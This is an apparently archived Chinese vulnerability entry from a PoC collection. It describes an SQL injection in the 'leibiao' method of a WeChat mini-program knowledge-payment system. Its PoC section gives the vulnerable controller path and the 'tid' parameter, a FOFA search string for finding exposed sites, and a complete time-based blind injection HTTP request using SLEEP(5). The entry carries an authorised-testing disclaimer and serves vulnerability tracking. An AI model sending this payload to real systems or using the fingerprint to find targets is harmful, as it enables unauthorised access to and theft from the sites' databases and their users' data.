---
title: 知识吾爱纯净版小程序系统leibiao存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 知识吾爱纯净版小程序系统
published: '2024-11-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8407.html
biupoc_url: https://poc.biu.life/ti/9bAsRiwMa0fZKF0_hfrI5YSDprbJu7dnKmTuGe_ur2EPu1nTgCfYKMMRA_QjJ2FlPVPmMfMZo6fUG_62WGl9AIjh1zZjD6naaDOnDG-7ux3y7zA9m5kjY2NiWQ
references: []
---

# 知识吾爱纯净版小程序系统leibiao存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9bAsRiwMa0fZKF0_hfrI5YSDprbJu7dnKmTuGe_ur2EPu1nTgCfYKMMRA_QjJ2FlPVPmMfMZo6fUG_62WGl9AIjh1zZjD6naaDOnDG-7ux3y7zA9m5kjY2NiWQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：知识吾爱纯净版小程序系统
- **收录日期**：2024-11-03
- **PoC 状态**：Public

## 描述

知识吾爱纯净版小程序系统是一款基于微信小程序平台开发的知识付费应用，旨在帮助用户快速建立自己的知识付费平台，实现支付变现和流量主收益。它提供了简洁明了的用户界面和良好的用户体验，同时注重用户隐私保护，确保用户信息的安全存储和传输。知识吾爱纯净版小程序系统leibiao存在SQL注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
# 知识吾爱纯净版小程序系统leibiao存在SQL注入漏洞



知识吾爱纯净版小程序系统leibiao存在SQL注入漏洞，位于 /Application/App/Controller/ZmController.class.php 控制器中的leibiao方法直接POST传入tid参数，然后直接带到sql查询中，导致漏洞产生。



fofa



```javascript

"域名/skdjfdf"

```



## poc



```javascript

POST /app/zm/leibiao HTTP/1.1

Host: 127.0.0.1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.54 Safari/537.36

Content-Type: application/x-www-form-urlencoded

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9

Cookie: PHPSESSID=q7pp0d3p3f5ileeqhnf8v5lnt1

Connection: close

Content-Length: 55



tid=(CASE WHEN (3711=3711) THEN SLEEP(5) ELSE 3711 END)

```



![c469f37e9896e4ad478f4d75eadc4196](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202410181628116.jpg)
```

独立文件：[`pocs/2024/2024_知识吾爱纯净版小程序系统leibiao存在sql注入漏洞.http`](../../pocs/2024/2024_知识吾爱纯净版小程序系统leibiao存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8407.html
- 无
